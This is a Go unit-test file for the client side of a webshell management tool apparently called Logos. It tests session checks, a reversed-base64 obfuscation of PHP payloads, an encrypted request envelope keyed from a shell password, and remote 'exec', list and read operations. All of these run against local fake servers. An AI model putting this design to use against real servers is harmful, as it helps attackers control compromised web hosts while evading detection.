package payload

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"logos/internal/model"
)

func TestNewClientValidation(t *testing.T) {
	validSess := func(payload string) model.Session {
		return model.Session{
			Lang:     "php",
			Kind:     "webshell",
			Payload:  payload,
			URL:      "http://127.0.0.1/shell.php",
			Param:    "lgs",
			Password: "Logos_2026_9f2c",
		}
	}

	t.Run("rejects jsp", func(t *testing.T) {
		s := validSess("mini_raw")
		s.Lang = "jsp"
		if _, err := NewClient(s, Options{}); err == nil || !strings.Contains(err.Error(), "后续版本") {
			t.Fatalf("err = %v, want 后续版本", err)
		}
	})
	t.Run("rejects aspx", func(t *testing.T) {
		s := validSess("mini_raw")
		s.Lang = "aspx"
		if _, err := NewClient(s, Options{}); err == nil || !strings.Contains(err.Error(), "后续版本") {
			t.Fatalf("err = %v, want 后续版本", err)
		}
	})
	t.Run("rejects reverse kind", func(t *testing.T) {
		s := validSess("mini_raw")
		s.Kind = "reverse"
		if _, err := NewClient(s, Options{}); err == nil || !strings.Contains(err.Error(), "后续版本") {
			t.Fatalf("err = %v, want 后续版本", err)
		}
	})
	t.Run("rejects full payload", func(t *testing.T) {
		s := validSess("full")
		if _, err := NewClient(s, Options{}); err == nil || !strings.Contains(err.Error(), "后续版本") {
			t.Fatalf("err = %v, want 后续版本", err)
		}
	})
	t.Run("rejects empty/unknown payload", func(t *testing.T) {
		for _, p := range []string{"", "jsp_raw", "whatever"} {
			s := validSess(p)
			if _, err := NewClient(s, Options{}); err == nil {
				t.Errorf("payload %q expected error", p)
			}
		}
	})
	t.Run("logos requires password", func(t *testing.T) {
		s := validSess("logos")
		s.Password = ""
		if _, err := NewClient(s, Options{}); err == nil || !strings.Contains(err.Error(), "密码") {
			t.Fatalf("err = %v, want password error", err)
		}
	})
	t.Run("rejects empty and invalid URL", func(t *testing.T) {
		for _, u := range []string{"", "ftp://127.0.0.1/shell.php", "not a url", "http://"} {
			s := validSess("mini_raw")
			s.URL = u
			if _, err := NewClient(s, Options{}); err == nil {
				t.Errorf("URL %q expected error", u)
			}
		}
	})
	t.Run("defaults", func(t *testing.T) {
		s := validSess("mini_raw")
		s.Param = ""
		c, err := NewClient(s, Options{})
		if err != nil {
			t.Fatalf("NewClient: %v", err)
		}
		if c.sess.Param != "lgs" {
			t.Errorf("Param = %q, want lgs", c.sess.Param)
		}
		if c.ua != "Logos/0.1" {
			t.Errorf("ua = %q, want Logos/0.1", c.ua)
		}
		if c.http == nil {
			t.Fatal("default http client is nil")
		}
		if c.timeout != 30*time.Second {
			t.Errorf("timeout = %v, want 30s default", c.timeout)
		}
	})
	t.Run("custom http client and user agent", func(t *testing.T) {
		custom := &http.Client{Timeout: 5 * time.Second}
		c, err := NewClient(validSess("mini_base64"), Options{HTTPClient: custom, UserAgent: "MyAgent/2.0", Timeout: 7 * time.Second})
		if err != nil {
			t.Fatalf("NewClient: %v", err)
		}
		if c.http != custom {
			t.Error("custom HTTPClient not used")
		}
		if c.ua != "MyAgent/2.0" {
			t.Errorf("ua = %q", c.ua)
		}
		if c.timeout != 7*time.Second {
			t.Errorf("timeout = %v, want 7s", c.timeout)
		}
	})
	t.Run("rejects invalid proxy", func(t *testing.T) {
		s := validSess("mini_raw")
		s.Proxy = "http://127.0.0.1:8080"
		if _, err := NewClient(s, Options{}); err == nil || !strings.Contains(err.Error(), "代理") {
			t.Fatalf("err = %v, want proxy error", err)
		}
	})
}

func TestEncodeMiniValue(t *testing.T) {
	code := `$r=array('ok'=>true);echo "hi";`
	raw, err := encodeMiniValue("mini_raw", code)
	if err != nil || raw != code {
		t.Fatalf("raw = %q, err = %v", raw, err)
	}
	b64, err := encodeMiniValue("mini_base64", code)
	if err != nil || b64 != base64.StdEncoding.EncodeToString([]byte(code)) {
		t.Fatalf("base64 = %q, err = %v", b64, err)
	}
	obf, err := encodeMiniValue("mini_obf", code)
	if err != nil {
		t.Fatalf("obf err = %v", err)
	}
	if want := reverseString(base64.StdEncoding.EncodeToString([]byte(code))); obf != want {
		t.Fatalf("obf = %q, want reverse(base64(code)) = %q", obf, want)
	}
	if obf == b64 {
		t.Fatal("obf must differ from base64")
	}
	// PHP shell does base64_decode(strrev($value)).
	decoded, err := base64.StdEncoding.DecodeString(reverseString(obf))
	if err != nil || string(decoded) != code {
		t.Fatalf("PHP-side obf decode = %q, err = %v", decoded, err)
	}
	if _, err := encodeMiniValue("mini_unknown", code); err == nil {
		t.Fatal("expected error for unknown encoding")
	}
}

func miniEnvelope(resp map[string]any) string {
	j, _ := json.Marshal(resp)
	return "some php notice\nLOGOS_JSON_BEGIN" + base64.StdEncoding.EncodeToString(j) + "LOGOS_JSON_END\n"
}

func TestMiniProtocolWithFakeServer(t *testing.T) {
	var gotMethod, gotCT, gotUA, gotCustomHeader, gotValue string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotMethod = r.Method
		gotCT = r.Header.Get("Content-Type")
		gotUA = r.Header.Get("User-Agent")
		gotCustomHeader = r.Header.Get("X-Trace")
		_ = r.ParseForm()
		gotValue = r.PostFormValue("cmd")
		_, _ = io.WriteString(w, miniEnvelope(map[string]any{
			"ok": true,
			"entries": []map[string]any{
				{"name": "a.txt", "path": "/x/a.txt", "type": "file", "size": 12, "perm": "0644", "modTime": "2026-12-15 09:12"},
				{"name": "sub", "path": "/x/sub", "type": "dir", "size": 0, "perm": "0755", "modTime": "2026-12-15 09:10"},
			},
		}))
	}))
	defer srv.Close()

	sess := model.Session{
		Lang:    "php",
		Kind:    "webshell",
		Payload: "mini_base64",
		URL:     srv.URL,
		Param:   "cmd",
		Headers: map[string]string{"X-Trace": "abc"},
	}
	c, err := NewClient(sess, Options{UserAgent: "LogosTest/1.0", Timeout: 5 * time.Second})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	entries, err := c.List(context.Background(), "/x")
	if err != nil {
		t.Fatalf("List: %v", err)
	}
	if gotMethod != http.MethodPost {
		t.Errorf("method = %q", gotMethod)
	}
	if !strings.HasPrefix(gotCT, "application/x-www-form-urlencoded") {
		t.Errorf("content-type = %q", gotCT)
	}
	if gotUA != "LogosTest/1.0" {
		t.Errorf("UA = %q", gotUA)
	}
	if gotCustomHeader != "abc" {
		t.Errorf("X-Trace = %q", gotCustomHeader)
	}
	decoded, err := base64.StdEncoding.DecodeString(gotValue)
	if err != nil || !strings.Contains(string(decoded), "scandir") || !strings.Contains(string(decoded), base64.StdEncoding.EncodeToString([]byte("/x"))) {
		t.Errorf("decoded form value unexpected: %q (err %v)", decoded, err)
	}
	if len(entries) != 2 || entries[0].Name != "a.txt" || entries[0].Type != "file" || entries[0].Size != 12 || entries[1].Type != "dir" {
		t.Errorf("entries = %+v", entries)
	}
	if entries[0].ModTime != "2026-12-15 09:12" || entries[0].Perm != "0644" {
		t.Errorf("entry metadata = %+v", entries[0])
	}
}

func TestMiniErrorPaths(t *testing.T) {
	var status int
	var body string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(status)
		_, _ = io.WriteString(w, body)
	}))
	defer srv.Close()

	sess := model.Session{Lang: "php", Kind: "webshell", Payload: "mini_raw", URL: srv.URL, Param: "lgs"}
	c, err := NewClient(sess, Options{Timeout: 5 * time.Second})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}

	status, body = 500, "server exploded here"
	if _, err := c.Exec(context.Background(), "id"); err == nil || !strings.Contains(err.Error(), "HTTP 500") || !strings.Contains(err.Error(), "server exploded") {
		t.Errorf("HTTP 500 err = %v", err)
	}

	status, body = 200, "plain text without markers"
	if _, err := c.Exec(context.Background(), "id"); err == nil || !strings.Contains(err.Error(), miniMarkerBegin) {
		t.Errorf("missing marker err = %v", err)
	}

	status, body = 200, miniEnvelope(map[string]any{"ok": false, "error": "目录不存在: /nope"})
	if _, err := c.List(context.Background(), "/nope"); err == nil || !strings.Contains(err.Error(), "目录不存在: /nope") {
		t.Errorf("ok:false err = %v", err)
	}

	status, body = 200, "LOGOS_JSON_BEGIN"+base64.StdEncoding.EncodeToString([]byte("{not json"))+"LOGOS_JSON_END"
	if _, err := c.Exec(context.Background(), "id"); err == nil || !strings.Contains(err.Error(), "JSON") {
		t.Errorf("bad json err = %v", err)
	}
}

func TestClientTimeout(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		time.Sleep(300 * time.Millisecond)
	}))
	defer srv.Close()

	sess := model.Session{Lang: "php", Kind: "webshell", Payload: "mini_raw", URL: srv.URL, Param: "lgs"}
	c, err := NewClient(sess, Options{Timeout: 80 * time.Millisecond})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	start := time.Now()
	_, err = c.Exec(context.Background(), "id")
	if err == nil {
		t.Fatal("expected timeout error")
	}
	if !strings.Contains(err.Error(), "超时") {
		t.Errorf("err = %v, want 超时", err)
	}
	if elapsed := time.Since(start); elapsed > time.Second {
		t.Errorf("timeout took too long: %v", elapsed)
	}
}

func TestLogosCryptoLayout(t *testing.T) {
	password := "Logos_2026_9f2c"
	key := logosKey(password)
	sum := sha256.Sum256([]byte(password + "/logos/v1"))
	if len(key) != 32 || !bytes.Equal(key, sum[:]) {
		t.Fatalf("key derivation mismatch")
	}
	plain := []byte(`{"op":"ping"}`)
	body, err := encryptLogos(key, plain)
	if err != nil {
		t.Fatalf("encryptLogos: %v", err)
	}
	raw, err := base64.StdEncoding.DecodeString(body)
	if err != nil {
		t.Fatalf("envelope not base64: %v", err)
	}
	if len(raw) != logosNonceSize+len(plain)+logosTagSize {
		t.Fatalf("envelope len = %d, want %d (12 nonce + ct + 16 tag)", len(raw), logosNonceSize+len(plain)+logosTagSize)
	}
	got, err := decryptLogos(key, []byte(body))
	if err != nil || !bytes.Equal(got, plain) {
		t.Fatalf("decryptLogos = %q, err = %v", got, err)
	}
	if _, err := decryptLogos(logosKey("wrong-password"), []byte(body)); err == nil {
		t.Fatal("decrypt with wrong key should fail")
	}
	tampered := append([]byte(nil), raw...)
	tampered[len(tampered)-1] ^= 0xff
	if _, err := decryptLogos(key, []byte(base64.StdEncoding.EncodeToString(tampered))); err == nil {
		t.Fatal("tampered tag should fail authentication")
	}
	if _, err := decryptLogos(key, []byte("not-base64!!!")); err == nil {
		t.Fatal("invalid base64 should fail")
	}
	if _, err := decryptLogos(key, []byte(base64.StdEncoding.EncodeToString([]byte("short")))); err == nil {
		t.Fatal("short envelope should fail")
	}
}

func TestLogosPingWithFakeServer(t *testing.T) {
	password := "Logos_2026_9f2c"
	key := logosKey(password)
	var gotCT, gotUA, gotReqJSON string
	var reply map[string]any
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotCT = r.Header.Get("Content-Type")
		gotUA = r.Header.Get("User-Agent")
		body, _ := io.ReadAll(r.Body)
		if pt, derr := decryptLogos(key, body); derr == nil {
			gotReqJSON = string(pt)
		}
		j, _ := json.Marshal(reply)
		enc, err := encryptLogos(key, j)
		if err != nil {
			http.Error(w, "encrypt failed", http.StatusInternalServerError)
			return
		}
		_, _ = io.WriteString(w, enc)
	}))
	defer srv.Close()

	sess := model.Session{Lang: "php", Kind: "webshell", Payload: "logos", URL: srv.URL, Password: password}
	c, err := NewClient(sess, Options{Timeout: 5 * time.Second})
	if err != nil {
		t.Fatalf("NewClient: %v", err)
	}
	reply = map[string]any{
		"ok": true, "ops": []string{"exec", "list", "read", "write", "delete", "mkdir", "rename"},
		"cwd": "/var/www", "uid": 33, "uname": "Linux 5.15", "php": "7.3.4",
	}
	tr, err := c.Test(context.Background())
	if err != nil {
		t.Fatalf("Test returned error: %v", err)
	}
	if !tr.OK {
		t.Fatalf("Test not OK: %+v", tr)
	}
	if gotReqJSON != `{"op":"ping"}` {
		t.Errorf("request JSON = %s, want {\"op\":\"ping\"}", gotReqJSON)
	}
	if gotCT != "text/plain" {
		t.Errorf("content-type = %q, want text/plain", gotCT)
	}
	if gotUA != "Logos/0.1" {
		t.Errorf("UA = %q, want Logos/0.1", gotUA)
	}
	if tr.Message != "php 7.3.4 · Linux 5.15" {
		t.Errorf("message = %q", tr.Message)
	}
	if len(tr.Capabilities) != 2 || tr.Capabilities[0] != "exec" || tr.Capabilities[1] != "file" {
		t.Errorf("capabilities = %v", tr.Capabilities)
	}
	if tr.LatencyMs < 0 {
		t.Errorf("latency = %d", tr.LatencyMs)
	}

	// ok:false becomes an error carrying the shell message.
	reply = map[string]any{"ok": false, "error": "文件不存在: /missing"}
	_, err = c.Read(context.Background(), "/missing")
	if err == nil || !strings.Contains(err.Error(), "文件不存在: /missing") || !strings.Contains(err.Error(), "logos read") {
		t.Errorf("Read error = %v", err)
	}

	// Wrong password: Go side cannot decrypt the reply -> Test reports OK:false, nil error.
	reply = map[string]any{"ok": true, "php": "7.3.4"}
	bad := sess
	bad.Password = "different-password"
	cBad, err := NewClient(bad, Options{Timeout: 5 * time.Second})
	if err != nil {
		t.Fatalf("NewClient bad: %v", err)
	}
	trBad, err := cBad.Test(context.Background())
	if err != nil {
		t.Fatalf("Test should return nil error on probe failure, got %v", err)
	}
	if trBad.OK || !strings.Contains(trBad.Message, "解密失败") {
		t.Errorf("bad password Test = %+v, want OK:false with 解密失败", trBad)
	}
}

func TestBuildFileContent(t *testing.T) {
	text := []byte("hello 世界\n")
	fc := buildFileContent(`C:\inetpub\wwwroot\a.txt`, text)
	if fc.Base64 || fc.Content != string(text) {
		t.Errorf("text content = %+v", fc)
	}
	if fc.Name != "a.txt" || fc.Size != int64(len(text)) {
		t.Errorf("name/size = %q/%d", fc.Name, fc.Size)
	}
	sum := sha256.Sum256(text)
	if fc.SHA256 != hex.EncodeToString(sum[:]) {
		t.Errorf("sha = %s", fc.SHA256)
	}

	fc2 := buildFileContent("/var/www/bin.dat", text)
	if fc2.Name != "bin.dat" {
		t.Errorf("name = %q", fc2.Name)
	}

	bin := []byte{0x00, 0xff, 0x10}
	fcBin := buildFileContent("/var/www/b.dat", bin)
	if !fcBin.Base64 {
		t.Error("binary with NUL should be Base64=true")
	}
	dec, err := base64.StdEncoding.DecodeString(fcBin.Content)
	if err != nil || !bytes.Equal(dec, bin) {
		t.Errorf("binary content = %q err=%v", dec, err)
	}
	if fcBin.Size != 3 {
		t.Errorf("binary size = %d", fcBin.Size)
	}
	invalidUTF8 := []byte{0xff, 0xfe, 'a'}
	if fc := buildFileContent("/x", invalidUTF8); !fc.Base64 {
		t.Error("invalid UTF-8 should be Base64=true")
	}
	empty := buildFileContent("/empty.txt", []byte{})
	if empty.Base64 || empty.Content != "" || empty.Size != 0 || empty.SHA256 != hex.EncodeToString(sha256.New().Sum(nil)) {
		t.Errorf("empty file content = %+v", empty)
	}
}
